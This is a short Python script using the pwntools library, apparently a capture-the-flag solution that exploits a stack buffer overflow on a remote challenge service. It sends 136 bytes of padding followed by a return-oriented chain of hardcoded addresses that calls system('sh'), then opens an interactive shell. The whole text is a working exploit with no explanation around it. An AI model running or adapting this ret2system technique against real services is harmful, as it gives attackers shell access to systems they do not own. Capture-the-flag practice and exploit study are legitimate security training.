from  pwn import *
host="4iyfienvmgp4bd45mknctbjpx4.env.ctf2.wetolink.com"
r=remote(host, 9997, ssl=True, sni=host)
payload=b"A"*(128+8)
sh_text_address=p64(0x600A90)
system_function_address=p64(0x4004C0)
return_address=p64(0x4006B3)
ret=p64(0x4006B4)
payload+=return_address
payload+=sh_text_address
payload+=ret
payload+=system_function_address
r.sendlineafter(b'Input:', payload)
r.interactive()